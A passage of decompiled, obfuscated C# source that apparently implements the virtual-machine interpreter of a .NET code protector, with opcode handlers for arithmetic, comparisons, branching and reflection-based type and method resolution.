			0 => ((_0005_2003)obj)._0008().ToInt64(), 
			20 => (long)((_0003_2006)obj)._0008().ToUInt64(), 
			19 => Convert.ToInt64(((_0008_0003)obj)._0008()), 
			_ => throw new Exception(_0006_001A._0008(588428856)), 
		};
	}

	private static void _0003_2006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008_2006 obj = (_0008_2006)_000E;
		_0008._0008((int)obj._0008());
	}

	private object _0008(object[] _0008, Type[] _000E, Type[] _0006, object[] _0003)
	{
		this._0006();
		if (_0008 == null)
		{
			_0008 = global::_000E_200B<object>._0008;
		}
		this.m__000F = _0003;
		this.m__0006_2001 = _000E;
		this.m__000E_2008 = _0006;
		this.m__0005_200A = this._0008(_0008);
		this.m__0002_200A = this._0008();
		try
		{
			global::_000E_2001 obj = new global::_000E_2001(this.m__0005_2001);
			try
			{
				using (this.m__000E_2001 = new _0003_2001_2000(obj))
				{
					this.m__0003_2001 = (uint)((global::_0008_2001)obj)._0008_2001_2008_2006_2000_0008();
					this.m__000E_2004 = false;
					this.m__0008_2008 = null;
					this.m__0008_2001 = 0u;
					this.m__0003 = 0u;
					this._0008();
					_000F();
				}
			}
			finally
			{
				((IDisposable)obj).Dispose();
			}
			Type type = this._0008(this.m__0008_200A._000E(), _000E: false);
			if (type != global::_0005_200A.m__0002_2001 && this._0008())
			{
				return global::_0005._0008(null, type)._0005_2008_2006_2000_0008(this._000E())._0005_2008_2006_2000_0008();
			}
			return null;
		}
		finally
		{
			for (int i = 0; i < this.m__0008_200A._0008().Length; i++)
			{
				_0003_2000 obj3 = this.m__0008_200A._0008()[i];
				if (obj3._0008())
				{
					_000F_2000 obj4 = (_000F_2000)this.m__0005_200A[i];
					Type type2 = this._0008(obj3._0008(), _000E: false);
					_0008[i] = global::_0005._0008(null, type2.GetElementType())._0005_2008_2006_2000_0008(obj4._0008())._0005_2008_2006_2000_0008();
				}
			}
			this.m__000F = null;
			this.m__0005_200A = null;
			this.m__0002_200A = null;
		}
	}

	private void _0008(Type _0008, object _000E, long _0006, Array _0003)
	{
		global::_0005 obj = global::_0005._0008(_000E, _0008);
		_0003.SetValue(obj._0005_2008_2006_2000_0008(), _0006);
	}

	private void _0008(long _0008)
	{
		this.m__000E_2001._0008()._0008_2001_2008_2006_2000_0008(_0008 - this.m__0008_2006);
	}

	private static void _0005_200A_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		_0008._0003(new global::_000F(checked(obj._0008() switch
		{
			1 => (byte)(uint)((global::_000F)obj)._0008(), 
			13 => (byte)(ulong)((_000E_2009)obj)._0008(), 
			19 => (byte)Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			8 => (byte)((_0005_2009)obj)._0008(), 
			0 => (IntPtr.Size != 4) ? ((byte)(ulong)(long)((_0005_2003)obj)._0008()) : ((byte)(uint)(int)((_0005_2003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		})));
	}

	private static void _0005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		global::_0005 obj = _0008._000E();
		if (_0008._0008(obj, type))
		{
			_0008._0003(obj);
		}
		else
		{
			_0008._0003(new _0008_200A());
		}
	}

	private void _0008(Stream _0008, string _000E)
	{
		this._0008(_0008, 0L, _000E);
	}

	private static void _000E_2008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005_2001(_0008: true);
	}

	private static void _000E_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000F(_0008: true);
	}

	private Type _0008(int _0008, global::_0003 _000E, ref bool _0006, bool _0003)
	{
		if (_000E._0008() == 0)
		{
			return this.m__0003_2008.ResolveType(_000E._0008());
		}
		_0008_2002 obj = (_0008_2002)_000E._0008();
		Type type = null;
		if (obj._0008())
		{
			if (obj._000E() != -1)
			{
				if (this.m__0006_2001 == null)
				{
					throw new InvalidOperationException(_0006_001A._0008(588429208));
				}
				type = this.m__0006_2001[obj._000E()];
			}
			else
			{
				if (obj._0008() == -1)
				{
					throw new Exception();
				}
				if (this.m__000E_2008 == null)
				{
					throw new InvalidOperationException(_0006_001A._0008(588429239));
				}
				type = this.m__000E_2008[obj._0008()];
			}
			Stack<_0006_2002> stack = global::_0003_2002._0008(obj._0008());
			type = global::_0003_2002._0008(type, stack);
			_0006 = false;
			return type;
		}
		string text = obj._0008();
		try
		{
			type = Type.GetType(text);
		}
		catch (BadImageFormatException)
		{
		}
		if (type == null)
		{
			int num = text.IndexOf(',');
			string text2 = text.Substring(0, num);
			string text3 = text.Substring(num + 1).Trim();
			Assembly assembly = global::_0003_2002._0005;
			if (text3.Equals(assembly.FullName, StringComparison.OrdinalIgnoreCase))
			{
				type = ((!text2.Equals(_0006_001A._0008(588428870), StringComparison.Ordinal)) ? assembly.GetType(text2) : global::_0005_200A.m__0005_2006);
			}
			else
			{
				Assembly[] assemblies = AppDomain.CurrentDomain.GetAssemblies();
				foreach (Assembly assembly2 in assemblies)
				{
					string value = null;
					try
					{
						value = assembly2.Location;
					}
					catch (NotSupportedException)
					{
					}
					if (string.IsNullOrEmpty(value) && assembly2.FullName.Equals(text3, StringComparison.OrdinalIgnoreCase))
					{
						type = assembly2.GetType(text2);
						if (type != null)
						{
							break;
						}
					}
				}
			}
			if (type == null && text2.StartsWith(_0006_001A._0008(588428887), StringComparison.Ordinal) && text2.Contains(_0006_001A._0008(588427509)))
			{
				try
				{
					Type[] types = Assembly.Load(text3).GetTypes();
					foreach (Type type2 in types)
					{
						if (type2.FullName == text2)
						{
							type = type2;
							break;
						}
					}
				}
				catch
				{
				}
			}
		}
		if (type == null)
		{
			throw new TypeLoadException(string.Format(_0006_001A._0008(588428913), text));
		}
		if (obj._000E())
		{
			if (obj._0008().Length != 0)
			{
				Type[] array = new Type[obj._0008().Length];
				for (int j = 0; j < obj._0008().Length; j++)
				{
					array[j] = this._0008(obj._0008()[j]._0008(), _0003);
				}
				Type genericTypeDefinition = global::_0003_2002._0008(type).GetGenericTypeDefinition();
				Stack<_0006_2002> stack2 = global::_0003_2002._0008(type);
				type = genericTypeDefinition.MakeGenericType(array);
				type = global::_0003_2002._0008(type, stack2);
			}
			_0006 = false;
		}
		return type;
	}

	private static void _0008_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (obj._0008() != 1)
		{
			throw new InvalidOperationException();
		}
		int num = ((global::_000F)obj)._0008();
		Stack<_0003_2001> stack = _0008._0008();
		if (stack.Count < 2)
		{
			throw new InvalidOperationException();
		}
		using _0003_2001 obj2 = stack.Pop();
		if (obj2 == null || obj2._0008._0006_2004_2008_2006_2000_0008() != num)
		{
			throw new InvalidOperationException();
		}
		_0003_2001 obj3 = stack.Peek();
		_0008._0008(obj3);
		_0008.m__0003 += (uint)obj2._0008._0008();
		_0008._0008((long)_0008.m__0003);
	}

	private global::_0005 _0008(global::_0005 _0008)
	{
		if (_0008._0008() == 1)
		{
			return new global::_000F(-((global::_000F)_0008)._0008());
		}
		if (_0008._0008() == 13)
		{
			return new _000E_2009(-((_000E_2009)_0008)._0008());
		}
		if (_0008._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(0.0 - ((_0005_2009)_0008)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
			{
				return this._0008((global::_0005)new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())));
			}
			return this._0008((global::_0005)new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())));
		}
		throw new InvalidOperationException();
	}

	private static void _0002_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		global::_0005 obj = _0008._000E();
		if (_0008._0008(obj, type))
		{
			_0008._0003(obj);
			return;
		}
		throw new InvalidCastException();
	}

	private static void _000E_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (!_0002(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0003_2008(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(0);
	}

	private static void _000F_2002(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		if ((obj2._0008() != 8) ? (!_0006(obj2, obj)) : (!_0003(obj2, obj)))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	[DebuggerNonUserCode]
	private MethodBase _0008(int _0008, global::_0003 _000E)
	{
		lock (global::_0005_200A.m__000E_200A)
		{
			bool flag = true;
			if (flag && global::_0005_200A.m__000E_200A.TryGetValue(_0008, out var value))
			{
				return (MethodBase)value;
			}
			if (_000E._0008() == 0)
			{
				MethodBase methodBase = this.m__0003_2008.ResolveMethod(_000E._0008());
				if (flag)
				{
					global::_0005_200A.m__000E_200A.Add(_0008, methodBase);
				}
				return methodBase;
			}
			_0008_200B obj = (_0008_200B)_000E._0008();
			if (obj._000E())
			{
				return this._0008(obj);
			}
			Type type = this._0008(obj._0008()._0008(), _000E: false);
			Type type2 = this._0008(obj._000E()._0008(), _000E: true);
			Type[] array = new Type[obj._0008().Length];
			for (int i = 0; i < array.Length; i++)
			{
				array[i] = this._0008(obj._0008()[i]._0008(), _000E: true);
			}
			if (type.IsGenericType)
			{
				flag = false;
			}
			if (obj._0008() == _0006_001A._0008(588428549))
			{
				ConstructorInfo constructorInfo = type.GetConstructor(BindingFlags.Instance | BindingFlags.Public | BindingFlags.NonPublic, null, CallingConventions.Any, array, null) ?? throw new Exception();
				if (flag)
				{
					global::_0005_200A.m__000E_200A.Add(_0008, constructorInfo);
				}
				return constructorInfo;
			}
			BindingFlags bindingAttr = global::_0005_200A._0008(obj._0008());
			MethodBase methodBase2 = null;
			try
			{
				methodBase2 = type.GetMethod(obj._0008(), bindingAttr, null, CallingConventions.Any, array, null);
			}
			catch (AmbiguousMatchException)
			{
				MethodInfo[] methods = type.GetMethods(bindingAttr);
				foreach (MethodInfo methodInfo in methods)
				{
					if (methodInfo.Name != obj._0008() || methodInfo.ReturnType != type2)
					{
						continue;
					}
					ParameterInfo[] parameters = methodInfo.GetParameters();
					if (parameters.Length != array.Length)
					{
						continue;
					}
					bool flag2 = false;
					for (int k = 0; k < array.Length; k++)
					{
						if (parameters[k].ParameterType != array[k])
						{
							flag2 = true;
							break;
						}
					}
					if (!flag2)
					{
						methodBase2 = methodInfo;
						break;
					}
				}
			}
			if (methodBase2 == null)
			{
				throw new Exception(string.Format(_0006_001A._0008(588428647), type.Name, obj._0008()));
			}
			if (flag)
			{
				global::_0005_200A.m__000E_200A.Add(_0008, methodBase2);
			}
			return methodBase2;
		}
	}

	private void _0002()
	{
		global::_0005 obj = _000E();
		global::_0003_2001 obj2 = (global::_0003_2001)_000E();
		_0008(obj2, obj);
	}

	private static void _0008_2002(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(global::_0005_200A.m__0002);
	}

	private static void _0005_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000F(_0008: false);
	}

	private static void _000F_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(uint));
	}

	private static void _0002_200B(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002(((_0008_2006)_000E)._0008());
	}

	private static void _0002_2002(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		_0008._0003(global::_0005._0008(fieldInfo.GetValue(null), fieldInfo.FieldType));
	}

	private _0008_2007[] _0008(_0003_2001_2000 _0008)
	{
		_0008_2007[] array = new _0008_2007[_0008._0008()];
		for (int i = 0; i < array.Length; i++)
		{
			array[i] = this._0008(_0008);
		}
		return array;
	}

	[_000E_2000(2)]
	private bool _000E([_0003_2004_2000(1)] MethodBase _0008, object _000E, ref object _0006, [_0003_2004_2000(new byte[] { 1, 2 })] object[] _0003)
	{
		if (!_0008.IsStatic && _000E != null && _0008.Name.Equals(_0006_001A._0008(588427672), StringComparison.Ordinal) && _0008 is MethodInfo { ReturnType: var returnType } && returnType.IsByRef)
		{
			Type elementType = returnType.GetElementType();
			int num = _0003.Length;
			if (num >= 1 && _0003[0] is int)
			{
				int[] array = new int[num];
				for (int i = 0; i < num; i++)
				{
					array[i] = (int)_0003[i];
				}
				_0002_2007 obj = new _0002_2007();
				obj._0008((Array)_000E);
				obj._0008(array);
				obj._0008(elementType);
				_0006 = obj;
				return true;
			}
		}
		return false;
	}

	private static void _000F_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(8);
	}

	private static void _0005_2001(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(new global::_000F(_0006(obj2, obj) ? 1 : 0));
	}

	private static void _0005_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(sbyte));
	}

	private static bool _000E(global::_0005 _0008, global::_0005 _000E)
	{
		bool result = false;
		switch (_0008._0008())
		{
		case 1:
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._000E(_0008, (global::_0005)new global::_000F(Convert.ToInt32(((_0008_0003)_000E)._0008())));
			}
			result = (uint)((global::_000F)_0008)._0008() < (uint)((global::_000F)_000E)._0008();
			break;
		case 13:
			if (_000E._0008() == 19)
			{
				return global::_0005_200A._000E(_0008, (global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_000E)._0008())));
			}
			if (_000E._0008() == 1)
			{
				return global::_0005_200A._000E(_0008, (global::_0005)new _000E_2009(((global::_000F)_000E)._0008()));
			}
			result = (ulong)((_000E_2009)_0008)._0008() < (ulong)((_000E_2009)_000E)._0008();
			break;
		case 19:
			return global::_0005_200A._000E((global::_0005)new _000E_2009(Convert.ToInt64(((_0008_0003)_0008)._0008())), _000E);
		case 8:
		{
			double num = ((_0005_2009)_0008)._0008();
			double num2 = ((_0005_2009)_000E)._0008();
			result = num < num2 || double.IsNaN(num) || double.IsNaN(num2);
			break;
		}
		}
		return result;
	}

	private static void _0006_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static void _0005(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		global::_0005 obj2 = _0008._000E();
		_0008._0003(_0008._000E(obj2, obj));
	}

	private global::_0005 _0006(global::_0005 _0008, global::_0005 _000E)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				int num = ((global::_000F)_0008)._0008();
				int num2 = ((global::_000F)_000E)._0008();
				return new global::_000F(num | num2);
			}
			if (_000E._0008() == 19)
			{
				int num3 = ((global::_000F)_0008)._0008();
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					long num4 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num3 | num4);
				}
				int num5 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				return new global::_000F(num3 | num5);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				long num6 = ((_000E_2009)_0008)._0008();
				long num7 = ((_000E_2009)_000E)._0008();
				return new _000E_2009(num6 | num7);
			}
			if (_000E._0008() == 19)
			{
				int num8 = ((global::_000F)_0008)._0008();
				long num9 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
				return new _000E_2009(num8 | num9);
			}
		}
		if (_0008._0008() == 19)
		{
			if (_000E._0008() == 1)
			{
				int num10 = ((global::_000F)_000E)._0008();
				Type underlyingType2 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008()) | num10);
				}
				return new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008()) | num10);
			}
			if (_000E._0008() == 13)
			{
				long num11 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
				long num12 = ((_000E_2009)_000E)._0008();
				return new _000E_2009(num11 | num12);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
				Type underlyingType4 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong) || underlyingType4 == typeof(long) || underlyingType4 == typeof(ulong))
				{
					long num13 = Convert.ToInt64(_0008._0005_2008_2006_2000_0008());
					long num14 = Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
					return new _000E_2009(num13 | num14);
				}
				int num15 = Convert.ToInt32(_0008._0005_2008_2006_2000_0008());
				int num16 = Convert.ToInt32(_000E._0005_2008_2006_2000_0008());
				return new global::_000F(num15 | num16);
			}
		}
		throw new InvalidOperationException();
	}

	private static BindingFlags _0008(bool _0008)
	{
		BindingFlags bindingFlags = BindingFlags.Public | BindingFlags.NonPublic;
		if (_0008)
		{
			return bindingFlags | BindingFlags.Static;
		}
		return bindingFlags | BindingFlags.Instance;
	}

	private static void _000E_2004_2000(_0005_200A _0008, global::_0005 _000E)
	{
		throw new NotSupportedException(_0006_001A._0008(588429248));
	}

	private static void _000F_2001_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0005(3);
	}

	private static void _000F_200B(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		if (_0002(_0008._000E(), obj))
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0002_2006(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_0008: true);
	}

	private void _000E(int _0008)
	{
		_0003(this.m__0002_200A[_0008]._0005_2008_2006_2000_0008());
	}

	private static void _000F_2007_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(3);
	}

	private static void _0006_2006_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0006(typeof(short));
	}

	private static void _0008_2009_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_000E);
	}

	private static void _0006_2001(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0008(typeof(long));
	}

	private void _0006(int _0008)
	{
		global::_0005 obj = _000E();
		this.m__0005_200A[_0008]._0005_2008_2006_2000_0008(obj);
	}

	private static void _0006_2002(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		double num = obj._0008() switch
		{
			1 => (uint)((global::_000F)obj)._0008(), 
			13 => (ulong)((_000E_2009)obj)._0008(), 
			19 => Convert.ToUInt64(((_0008_0003)obj)._0008()), 
			_ => throw new InvalidOperationException(), 
		};
		_0005_2009 obj2 = new _0005_2009();
		obj2._0008(num);
		_0008._0003(obj2);
	}

	private static void _0005_2007(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		FieldInfo fieldInfo = _0008._0008(num);
		global::_0005 obj = _0008._000E();
		global::_0003_2001 obj2 = obj as global::_0003_2001;
		object obj3 = ((obj2 == null) ? obj._0005_2008_2006_2000_0008() : _0008._0008(obj2)._0005_2008_2006_2000_0008());
		_0008._0003(new _0006_2000(fieldInfo, obj3, obj2));
	}

	private static void _0005_2003(_0005_200A _0008, global::_0005 _000E)
	{
		int num = ((global::_000F)_000E)._0008();
		Type type = _0008._0008(num, _000E: true);
		_0008._000E(type);
	}

	private string _0008(_000E_2004_2000 _0008)
	{
		Type type = this._0008(_0008._0008(), _000E: false);
		_0003_2000[] array = _0008._0008();
		string[] array2 = new string[array.Length];
		for (int i = 0; i < array.Length; i++)
		{
			array2[i] = this._0008(array[i]._0008(), _000E: false)?.FullName;
		}
		string text = string.Join(_0006_001A._0008(588429139), array2);
		return type.FullName + _0006_001A._0008(588427509) + _0008._0008() + _0006_001A._0008(588429146) + text + _0006_001A._0008(588429154);
	}

	private bool _0008(MethodInfo _0008, _0008_200B _000E, Type[] _0006, out int _0003)
	{
		_0003 = 0;
		if (!_0008.IsGenericMethodDefinition)
		{
			return false;
		}
		ParameterInfo[] parameters = _0008.GetParameters();
		if (parameters.Length != _000E._0008().Length)
		{
			return false;
		}
		if (_0008.GetGenericArguments().Length != _000E._000E().Length)
		{
			return false;
		}
		for (int i = -1; i < parameters.Length; i++)
		{
			Type type = ((i == -1) ? _0008.ReturnType : parameters[i].ParameterType);
			if (_0006 != null && type.IsGenericParameter && type.DeclaringMethod != null)
			{
				type = _0006[type.GenericParameterPosition] ?? type;
			}
			global::_0003 obj = ((i == -1) ? _000E._000E() : _000E._0008()[i]);
			if (obj != null)
			{
				if (!this._0008(type, obj, out var num))
				{
					return false;
				}
				if (i >= 0)
				{
					_0003 += num;
				}
			}
		}
		return true;
	}

	private static bool _000E()
	{
		return false;
	}

	private static void _0008_2001_2007(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002(_0008: true);
	}

	private static bool _0002(global::_0005 _0008, global::_0005 _000E)
	{
		bool result = false;
		switch (_0008._0008())
		{
		case 1:
			result = ((_000E._0008() != 19) ? ((_000E._0008() != 7 || _000E._0005_2008_2006_2000_0008() != null) ? (((global::_000F)_0008)._0008() == ((global::_000F)_000E)._0008()) : (((global::_000F)_0008)._0008() == 0)) : (((global::_000F)_0008)._0008() == Convert.ToInt64(((_0008_0003)_000E)._0008())));
			break;
		case 13:
			result = ((_000E._0008() != 19) ? ((_000E._0008() != 7 || _000E._0005_2008_2006_2000_0008() != null) ? (((_000E_2009)_0008)._0008() == ((_000E_2009)_000E)._0008()) : (((_000E_2009)_0008)._0008() == 0)) : (((_000E_2009)_0008)._0008() == Convert.ToInt64(((_0008_0003)_000E)._0008())));
			break;
		case 0:
			result = ((_000E._0008() == 7 && _000E._0005_2008_2006_2000_0008() == null) ? (((_0005_2003)_0008)._0008() == IntPtr.Zero) : ((_000E._0008() != 1) ? ((_000E._0008() != 13) ? (((_0005_2003)_0008)._0008() == ((_0005_2003)_000E)._0008()) : (((_0005_2003)_0008)._0008() == new IntPtr(((_000E_2009)_000E)._0008()))) : (((_0005_2003)_0008)._0008() == new IntPtr(((global::_000F)_000E)._0008()))));
			break;
		case 20:
			result = ((_000E._0008() == 7 && _000E._0005_2008_2006_2000_0008() == null) ? (((_0003_2006)_0008)._0008() == UIntPtr.Zero) : ((_000E._0008() != 1) ? ((_000E._0008() != 13) ? (((_0003_2006)_0008)._0008() == ((_0003_2006)_000E)._0008()) : (((_0003_2006)_0008)._0008() == new UIntPtr((ulong)((_000E_2009)_000E)._0008()))) : (((_0003_2006)_0008)._0008() == new UIntPtr((uint)((global::_000F)_000E)._0008()))));
			break;
		case 7:
			result = _0008._0005_2008_2006_2000_0008() == _000E._0005_2008_2006_2000_0008();
			break;
		case 25:
			result = (_000E._0008() != 7 || _000E._0005_2008_2006_2000_0008() != null) && ((_0006_2005)_0008)._0008() == ((_0006_2005)_000E)._0008();
			break;
		case 19:
		{
			_0008_0003 obj9 = (_0008_0003)_0008;
			if (_000E._0008() == 19)
			{
				result = Convert.ToInt64(obj9._0008()) == Convert.ToInt64(((_0008_0003)_000E)._0008());
			}
			else if (obj9._0008() == null)
			{
				result = _000E._0005_2008_2006_2000_0008() == null;
			}
			else if (_000E._0005_2008_2006_2000_0008() != null)
			{
				result = Convert.ToInt64(obj9._0008()) == Convert.ToInt64(_000E._0005_2008_2006_2000_0008());
			}
			break;
		}
		case 8:
		{
			double d = ((_0005_2009)_0008)._0008();
			double num = ((_0005_2009)_000E)._0008();
			result = !double.IsNaN(d) && !double.IsNaN(num) && d.Equals(num);
			break;
		}
		case 11:
		case 24:
		{
			_0003_2007 obj7 = (_0003_2007)_0008;
			_0003_2007 obj8 = (_0003_2007)_000E;
			result = obj7._0003_2007_2008_2006_2000_0008(obj8);
			break;
		}
		case 18:
		{
			_0006_2000 obj5 = (_0006_2000)_0008;
			_0006_2000 obj6 = (_0006_2000)_000E;
			result = obj5._0008() == obj6._0008() && obj5._0008() == obj6._0008();
			break;
		}
		case 23:
		{
			_0002_2001 obj3 = (_0002_2001)_0008;
			_0002_2001 obj4 = (_0002_2001)_000E;
			result = obj3._0008() == obj4._0008();
			break;
		}
		case 2:
		{
			_000F_2000 obj = (_000F_2000)_0008;
			result = _0002(((_000F_2000)_000E)._0008(), obj._0008());
			break;
		}
		default:
			result = _0008._0005_2008_2006_2000_0008() == _000E._0005_2008_2006_2000_0008();
			break;
		}
		return result;
	}

	private void _0008(Type _0008)
	{
		global::_0003_2001 obj = (global::_0003_2001)_000E();
		_0003(global::_0005._0008(this._0008(obj)._0005_2008_2006_2000_0008(), _0008));
	}

	private static void _0005_2000_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0002();
	}

	private static bool _0008(uint _0008, uint _000E, uint _0006)
	{
		if (_0008 >= _000E)
		{
			return _0008 <= _000E + _0006;
		}
		return false;
	}

	private global::_0005 _0008(global::_0005 _0008, global::_0005 _000E, bool _0006)
	{
		if (_0008._0008() == 1)
		{
			if (_000E._0008() == 1)
			{
				if (!_0006)
				{
					int num = ((global::_000F)_0008)._0008();
					int num2 = ((global::_000F)_000E)._0008();
					return new global::_000F(num / num2);
				}
				int num3 = ((global::_000F)_0008)._0008();
				uint num4 = (uint)((global::_000F)_000E)._0008();
				return new global::_000F((int)((uint)num3 / num4));
			}
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._000E(new _000E_2009(((global::_000F)_0008)._0008()), _000E, _0006);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType == typeof(long) || underlyingType == typeof(ulong))
				{
					return global::_0005_200A._000E(new _000E_2009(((global::_000F)_0008)._0008()), new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006);
				}
				return this._0008(_0008, (global::_0005)new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 13)
		{
			if (_000E._0008() == 13)
			{
				return global::_0005_200A._000E(_0008, _000E, _0006);
			}
			if (_000E._0008() == 1)
			{
				return global::_0005_200A._000E(_0008, new _000E_2009(((global::_000F)_000E)._0008()), _0006);
			}
			if (_000E._0008() == 19)
			{
				Type underlyingType2 = Enum.GetUnderlyingType(_000E._0005_2008_2006_2000_0008().GetType());
				if (underlyingType2 == typeof(long) || underlyingType2 == typeof(ulong))
				{
					return global::_0005_200A._000E(_0008, new _000E_2009(Convert.ToInt64(_000E._0005_2008_2006_2000_0008())), _0006);
				}
				return global::_0005_200A._000E(_0008, new global::_000F(Convert.ToInt32(_000E._0005_2008_2006_2000_0008())), _0006);
			}
		}
		if (_0008._0008() == 8 && _000E._0008() == 8)
		{
			_0005_2009 obj = new _0005_2009();
			obj._0008(((_0005_2009)_0008)._0008() / ((_0005_2009)_000E)._0008());
			return obj;
		}
		if (_0008._0008() == 19)
		{
			Type underlyingType3 = Enum.GetUnderlyingType(_0008._0005_2008_2006_2000_0008().GetType());
			if (underlyingType3 == typeof(long) || underlyingType3 == typeof(ulong))
			{
				return this._0008((global::_0005)new _000E_2009(Convert.ToInt64(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
			}
			return this._0008((global::_0005)new global::_000F(Convert.ToInt32(_0008._0005_2008_2006_2000_0008())), _000E, _0006);
		}
		throw new InvalidOperationException();
	}

	private static void _0008_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._000E(_0008: true, _000E: true);
	}

	private static void _0002_2001(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		bool flag = false;
		if (obj._0008() switch
		{
			1 => ((global::_000F)obj)._0008() == 0, 
			13 => ((_000E_2009)obj)._0008() == 0, 
			0 => ((_0005_2003)obj)._0008() == IntPtr.Zero, 
			20 => ((_0003_2006)obj)._0008() == UIntPtr.Zero, 
			7 => ((_0008_200A)obj)._0008() == null, 
			19 => !Convert.ToBoolean(((_0008_0003)obj)._0008()), 
			_ => obj._0005_2008_2006_2000_0008() == null, 
		})
		{
			uint num = ((_000F_2008)_000E)._0008();
			_0008._0008(num);
		}
	}

	private static void _0006_2002_2000(_0005_200A _0008, global::_0005 _000E)
	{
		global::_0005 obj = _0008._000E();
		uint num = obj._0008() switch
		{
			1 => (uint)((global::_000F)obj)._0008(), 
			13 => (uint)((_000E_2009)obj)._0008(), 
			19 => (uint)Convert.ToInt64(obj._0005_2008_2006_2000_0008()), 
			_ => throw new InvalidOperationException(), 
		};
		global::_000F[] array = (global::_000F[])((global::_0005_2001)_000E)._0008();
		if (num < array.Length)
		{
			uint num2 = (uint)array[num]._0008();
			_0008._0008(num2);
		}
	}

	private static void _0002_2005_2000(_0005_200A _0008, global::_0005 _000E)
	{
		_0008._0003(_0008: false);
	}

	private global::_0005 _000E()
	{
		global::_0005 obj = this.m__000F_2004;
		if (obj != null)
		{
			this.m__000F_2004 = this.m__0003_2006;
			this.m__0003_2006 = null;
			return obj;
		}
		return this.m__0008_2004.Pop();
	}

	private Type _0008(int _0008, bool _000E)
	{
		Type type;
		lock (global::_0005_200A.m__000E_200A)
		{
			bool flag = true;
			if (flag && global::_0005_200A.m__000E_200A.TryGetValue(_0008, out var value))
			{
				type = (Type)value;
			}
			else
			{
				global::_0003 obj = this._0008(_0008);
